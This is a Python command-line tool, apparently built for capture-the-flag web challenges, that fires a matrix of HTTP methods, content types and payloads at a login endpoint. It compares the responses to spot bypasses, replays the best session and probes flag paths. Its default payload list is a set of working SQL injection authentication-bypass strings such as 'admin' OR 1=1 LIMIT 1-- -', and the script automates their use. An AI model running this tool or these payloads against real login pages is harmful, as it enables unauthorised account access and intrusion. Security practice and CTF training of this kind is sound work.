#!/usr/bin/env python3
"""web_matrix.py - generic method/content-type/payload matrix.

Why: a login endpoint once looked "broken" because GET returned 500, while
POST authenticated before rendering. Never judge an endpoint from one method.

This tool:
  * sends a baseline (default GET) and a matrix of methods x content types x
    payloads;
  * compares status / length / Location / Set-Cookie / body hash;
  * optionally follows a candidate session to flag-looking paths;
  * works with arbitrary methods, headers, cookies, proxy, auth.

Payload formats (one per line / --payload):
  admin
  username=admin&password=admin
  {"username":"admin","password":"admin"}
  {"json":{"username":"admin"}}     # explicit JSON body
  {"raw":"...","content_type":"text/plain"}

Default suite covers login forms with username/password fields (auth/SQLi family).
Use --no-default-payloads for a pure custom matrix.

Examples:
  python web_matrix.py http://127.0.0.1:8000/login
  python web_matrix.py https://target/api/login --payload-file payloads.txt \
    --methods POST --content-types json,form --headers 'X: 1'
  python web_matrix.py http://target/search --methods GET --payload-file queries.txt \
    --flag-paths /flag,/admin/flag --json
"""

from __future__ import annotations

import argparse
import hashlib
import json
import re
import sys
import time
from dataclasses import dataclass
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

try:
    import requests
except Exception as exc:  # pragma: no cover
    requests = None
    _REQUESTS_ERROR = exc

UA = "Mozilla/5.0 (X11; Linux x86_64) web-matrix/2.0"
FLAG_RE = re.compile(r"(?i)\b(?:flag|ctf|BaseCTF|DASCTF|CTF2)\{[^}\n]{1,200}\}")
DEFAULT_AUTH_PAYLOADS = [
    ("normal", "username=admin&password=admin"),
    ("dash-space", "username=admin' -- &password=x"),
    ("dash-dash", "username=admin' -- -&password=x"),
    ("hash", "username=admin'#&password=x"),
    ("or-limit", "username=admin' OR 1=1 LIMIT 1-- -&password=x"),
    ("or-limit-noprefix", "username=' OR 1=1 LIMIT 1-- -&password=x"),
    ("or-basic", "username=admin' OR 1=1-- -&password=x"),
    ("or-hash", "username=admin' OR 1=1#&password=x"),
    ("or-quoted", "username=admin' OR '1'='1&password=x"),
    ("or-quoted2", "username=' OR '1'='1' -- -&password=x"),
    ("doublequote", 'username=admin" OR "1"="1&password=x'),
    ("paren", "username=admin') OR ('1'='1&password=x"),
    ("offset", "username=admin' OR 1=1 LIMIT 1 OFFSET 0-- -&password=x"),
]


@dataclass
class Response:
    status: int
    headers: dict[str, str]
    body: bytes
    elapsed_ms: float
    url: str = ""

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", "replace")

    @property
    def sig(self) -> dict[str, Any]:
        return {
            "status": self.status,
            "len": len(self.body),
            "sha": hashlib.sha256(self.body).hexdigest()[:12],
            "loc": self.headers.get("Location", ""),
            "cookie": bool(self.headers.get("Set-Cookie")),
            "ctype": self.headers.get("Content-Type", "").split(";")[0],
        }


def parse_headers(values: list[str] | None) -> dict[str, str]:
    out: dict[str, str] = {}
    for raw in values or []:
        if ":" not in raw:
            raise SystemExit(f"invalid header (Name: value): {raw}")
        name, value = raw.split(":", 1)
        out[name.strip()] = value.strip()
    return out


def parse_cookies(values: list[str] | None) -> dict[str, str]:
    out: dict[str, str] = {}
    for raw in values or []:
        for part in raw.split(";"):
            if "=" in part:
                name, value = part.split("=", 1)
                out[name.strip()] = value.strip()
    return out


def add_query(url: str, payload: str) -> str:
    try:
        pairs = parse_qsl(payload, keep_blank_values=True)
    except Exception:
        pairs = [("q", payload)]
    parsed = urlparse(url)
    existing = parse_qsl(parsed.query, keep_blank_values=True)
    query = urlencode(existing + pairs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, query, parsed.fragment))


def payload_body(payload: str) -> tuple[dict[str, str] | None, bytes | None, str]:
    """Return (form_fields, raw_body, content_type) for a payload string."""
    text = payload.strip()
    if text.startswith("{"):
        try:
            obj = json.loads(text)
        except json.JSONDecodeError:
            return None, text.encode(), "text/plain"
        if isinstance(obj, dict) and set(obj) == {"raw"}:
            return None, str(obj["raw"]).encode(), str(obj.get("content_type") or "text/plain")
        if isinstance(obj, dict) and set(obj) == {"json"} and isinstance(obj["json"], dict):
            return None, json.dumps(obj["json"]).encode(), "application/json"
        if isinstance(obj, dict):
            return None, json.dumps(obj).encode(), "application/json"
        return None, text.encode(), "text/plain"
    if "=" in text and "&" in text or (text.count("=") == 1 and not re.search(r"[\s'\"]", text)):
        # query-string-like; caller decides form vs query
        return dict(parse_qsl(text, keep_blank_values=True)), None, "application/x-www-form-urlencoded"
    return None, text.encode(), "text/plain"


def make_request(
    method: str,
    url: str,
    payload: str | None,
    content_type: str,
    headers: dict[str, str],
    cookies: dict[str, str],
    proxy: str | None,
    timeout: float,
    follow: bool,
    insecure: bool,
) -> Response:
    if requests is None:
        raise SystemExit(f"requests is not installed: {_REQUESTS_ERROR}")
    method = method.upper()
    target = url
    data: Any = None
    body: bytes | None = None
    form_fields: dict[str, str] | None = None
    if payload:
        form_fields, body, detected = payload_body(payload)
        if content_type == "auto":
            content_type = detected
        if method in ("GET", "HEAD", "DELETE", "OPTIONS") and form_fields is not None:
            target = add_query(url, payload)
        elif body is not None:
            data = body
        elif form_fields is not None:
            if content_type == "application/json":
                data = json.dumps(form_fields).encode()
            elif content_type == "text/plain":
                data = payload.encode()
            elif content_type == "multipart/form-data":
                data = form_fields  # requests encodes files only if files=; force below
            else:
                data = form_fields
    if content_type == "application/json" and isinstance(data, dict):
        data = json.dumps(data).encode()
    if content_type == "multipart/form-data" and isinstance(data, dict):
        # requests only builds multipart with files; use a tuple field trick
        data = {k: (None, str(v)) for k, v in data.items()}
    request_headers = dict(headers)
    if payload and content_type not in ("auto", ""):
        request_headers.setdefault("Content-Type", content_type)
    started = time.monotonic()
    try:
        resp = requests.request(
            method,
            target,
            data=data,
            headers=request_headers,
            cookies=cookies,
            proxies={"http": proxy, "https": proxy} if proxy else None,
            timeout=timeout,
            allow_redirects=follow,
            verify=not insecure,
        )
        elapsed = (time.monotonic() - started) * 1000
        body_bytes = resp.content or b""
        return Response(resp.status_code, {k: v for k, v in resp.headers.items()}, body_bytes, elapsed, str(resp.url))
    except Exception as exc:  # noqa: BLE001
        return Response(0, {"x-error": str(exc)}, b"", (time.monotonic() - started) * 1000)


def diff_score(base: Response, cur: Response) -> int:
    b, c = base.sig, cur.sig
    score = 0
    if c["status"] != b["status"]:
        score += 4 if 300 <= c["status"] < 400 else 3 if c["status"] == 200 else 0
    if c["cookie"] and not b["cookie"]:
        score += 4
    if c["loc"] and c["loc"] != b["loc"]:
        score += 2
    if abs(c["len"] - b["len"]) > max(20, 0.1 * max(b["len"], 1)):
        score += 1
    if c["sha"] != b["sha"]:
        score += 1
    if c["status"] == 0:
        score -= 2
    return score


def extract_flag(text: str, regex: re.Pattern[str]) -> str:
    hit = regex.search(text)
    return hit.group(0) if hit else ""


def walk_flags(
    base_url: str,
    paths: list[str],
    headers: dict[str, str],
    cookies: dict[str, str],
    proxy: str | None,
    timeout: float,
    insecure: bool,
    regex: re.Pattern[str],
) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    parsed = urlparse(base_url)
    root = f"{parsed.scheme}://{parsed.netloc}"
    session = requests.Session()
    session.headers.update(headers)
    session.cookies.update(cookies)
    for path in paths:
        if not path:
            continue
        url = path if path.startswith(("http://", "https://")) else root + (path if path.startswith("/") else "/" + path)
        try:
            resp = session.get(url, timeout=timeout, allow_redirects=True, verify=not insecure, proxies={"http": proxy, "https": proxy} if proxy else None)
            text = resp.content.decode("utf-8", "replace")
            flag = extract_flag(text, regex)
            out.append({"status": resp.status_code, "path": path, "len": len(resp.content), "flag": flag})
            if flag:
                break
        except Exception as exc:  # noqa: BLE001
            out.append({"status": 0, "path": path, "error": str(exc), "flag": ""})
    return out


def main(argv: list[str] | None = None) -> int:
    p = argparse.ArgumentParser(description="Generic method/content-type/payload matrix")
    p.add_argument("url")
    p.add_argument("--methods", default="GET,POST", help="comma list")
    p.add_argument("--content-types", default="form,json,multipart,text", help="form,json,multipart,text,auto")
    p.add_argument("--payload", action="append", default=[], help="payload line/JSON")
    p.add_argument("--payload-file")
    p.add_argument("--no-default-payloads", action="store_true")
    p.add_argument("--user-field", default="")
    p.add_argument("--pass-field", default="")
    p.add_argument("--headers", action="append", default=[])
    p.add_argument("--cookies", action="append", default=[])
    p.add_argument("--proxy")
    p.add_argument("--timeout", type=float, default=10)
    p.add_argument("--sleep", type=float, default=0.05)
    p.add_argument("--max-requests", type=int, default=200)
    p.add_argument("--follow", action="store_true")
    p.add_argument("--insecure", action="store_true")
    p.add_argument("--baseline-method", default="GET")
    p.add_argument("--no-baseline", action="store_true")
    p.add_argument("--flag-paths", default="/admin/flag,/flag,/flag.txt,/api/flag,/dashboard")
    p.add_argument("--flag-regex", default=FLAG_RE.pattern)
    p.add_argument("--json", action="store_true")
    p.add_argument("--dry-run", action="store_true")
    args = p.parse_args(argv)
    if requests is None:
        print(f"web_matrix: requests is not installed: {_REQUESTS_ERROR}", file=sys.stderr)
        return 2

    payloads: list[tuple[str, str]] = []
    if not args.no_default_payloads and not args.payload and not args.payload_file:
        payloads = [(name, line) for name, line in DEFAULT_AUTH_PAYLOADS]
        if args.user_field or args.pass_field:
            # field overrides: rewrite username/password keys
            uf = args.user_field or "username"
            pf = args.pass_field or "password"
            if uf != "username" or pf != "password":
                payloads = [(name, line.replace("username=", f"{uf}=").replace("password=", f"{pf}=")) for name, line in payloads]
    else:
        lines = list(args.payload)
        if args.payload_file:
            with open(args.payload_file, encoding="utf-8") as fh:
                lines.extend(ln.strip() for ln in fh if ln.strip() and not ln.lstrip().startswith("#"))
        if not lines:
            lines = [""]
        payloads = [(f"p{i:03d}", line) for i, line in enumerate(lines, 1)]

    methods = [m.strip().upper() for m in args.methods.split(",") if m.strip()]
    ctypes = []
    for raw in args.content_types.split(","):
        raw = raw.strip().lower()
        ctypes.append({
            "form": "application/x-www-form-urlencoded",
            "json": "application/json",
            "multipart": "multipart/form-data",
            "text": "text/plain",
            "auto": "auto",
        }.get(raw, raw))
    headers = parse_headers(args.headers)
    cookies = parse_cookies(args.cookies)
    flag_re = re.compile(args.flag_regex)

    if args.dry_run:
        print(json.dumps({"payloads": len(payloads), "methods": methods, "content_types": ctypes, "max_requests": args.max_requests}, indent=2))
        return 0

    base = Response(0, {}, b"", 0)
    if not args.no_baseline:
        base = make_request(args.baseline_method, args.url, None, "auto", headers, cookies, args.proxy, args.timeout, args.follow, args.insecure)

    rows: list[dict[str, Any]] = []
    probes = 0
    for name, payload in payloads:
        for method in methods:
            for ctype in ctypes:
                if probes >= args.max_requests:
                    break
                probes += 1
                cur = make_request(method, args.url, payload, ctype, headers, cookies, args.proxy, args.timeout, args.follow, args.insecure)
                row = {
                    **cur.sig,
                    "name": name,
                    "method": method,
                    "ctype": ctype,
                    "request_ctype": ctype,
                    "response_ctype": cur.sig.get("ctype", ""),
                    "payload": payload,
                    "diff": diff_score(base, cur),
                    "body_preview": cur.text[:200],
                }
                flag = extract_flag(cur.text, flag_re)
                if flag:
                    row["flag"] = flag
                rows.append(row)
                if flag:
                    break
            if rows and rows[-1].get("flag"):
                break
        if rows and rows[-1].get("flag"):
            break

    rows.sort(key=lambda r: (-r["diff"], r["name"], r["method"], r["ctype"]))
    candidates = [r for r in rows if r.get("cookie") or 300 <= r["status"] < 400 or r.get("flag")]
    flag_hit = next((r["flag"] for r in rows if r.get("flag")), "")
    flag_walk: list[dict[str, Any]] = []
    if candidates and not flag_hit:
        best = candidates[0]
        # Replay the best candidate with a session to pick up cookies, then walk flag paths.
        # Use requests session via a simple replay using make_request cookies is not enough for redirects;
        # do a dedicated session request.
        try:
            session = requests.Session()
            session.headers.update(headers)
            session.cookies.update(cookies)
            form_fields, body, detected = payload_body(best["payload"])
            req_kwargs: dict[str, Any] = {"timeout": args.timeout, "allow_redirects": True, "verify": not args.insecure}
            if args.proxy:
                req_kwargs["proxies"] = {"http": args.proxy, "https": args.proxy}
            if best["method"] in ("GET", "HEAD", "DELETE", "OPTIONS"):
                target = add_query(args.url, best["payload"])
                session.request(best["method"], target, **req_kwargs)
            else:
                replay_ctype = str(best.get("request_ctype") or best.get("ctype") or "application/x-www-form-urlencoded")
                if body is not None:
                    req_kwargs["data"] = body
                elif form_fields is not None:
                    if replay_ctype == "application/json":
                        req_kwargs["data"] = json.dumps(form_fields).encode()
                    elif replay_ctype == "multipart/form-data":
                        req_kwargs["data"] = {k: (None, str(v)) for k, v in form_fields.items()}
                    elif replay_ctype == "text/plain":
                        req_kwargs["data"] = best["payload"].encode()
                    else:
                        req_kwargs["data"] = form_fields
                req_kwargs["headers"] = {"Content-Type": replay_ctype}
                session.request(best["method"], args.url, **req_kwargs)
            cookie_dict = requests.utils.dict_from_cookiejar(session.cookies)
            flag_walk = walk_flags(args.url, [p.strip() for p in args.flag_paths.split(",") if p.strip()], headers, cookie_dict, args.proxy, args.timeout, args.insecure, flag_re)
            for item in flag_walk:
                if item.get("flag"):
                    flag_hit = item["flag"]
                    break
        except Exception as exc:  # noqa: BLE001
            flag_walk = [{"error": str(exc)}]

    result = {
        "ok": True,
        "url": args.url,
        "baseline": base.sig,
        "probes": probes,
        "rows": rows[:30],
        "candidates": candidates[:10],
        "flag": flag_hit,
        "flag_walk": flag_walk,
    }
    if args.json:
        print(json.dumps(result, ensure_ascii=False, indent=2))
    else:
        print(f"[baseline] {base.sig}")
        print(f"[matrix] {probes} probes")
        print(f"{'name':16} {'method':6} {'ctype':10} {'st':>3} {'len':>6} {'loc':18} {'cookie':6} {'diff':>4}")
        for row in rows[:20]:
            print(
                f"{row['name']:16} {row['method']:6} {row['ctype']:10} {row['status']:>3} "
                f"{row['len']:>6} {str(row['loc'])[:18]:18} {str(row['cookie']):6} {row['diff']:>4}"
            )
        if flag_hit:
            print(f"\nFLAG: {flag_hit}")
        elif candidates:
            print(f"\n[+] candidate: {candidates[0]['name']}/{candidates[0]['method']}/{candidates[0]['ctype']} -> {candidates[0]['status']} {candidates[0]['loc']}")
            for item in flag_walk:
                print(f"    {item.get('status')} {item.get('path')} {('FLAG ' + item['flag']) if item.get('flag') else ''}")
            if flag_hit:
                print(f"\nFLAG: {flag_hit}")
        else:
            print("\n[-] no differential candidate; try different payloads/fields, not 'broken' yet")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
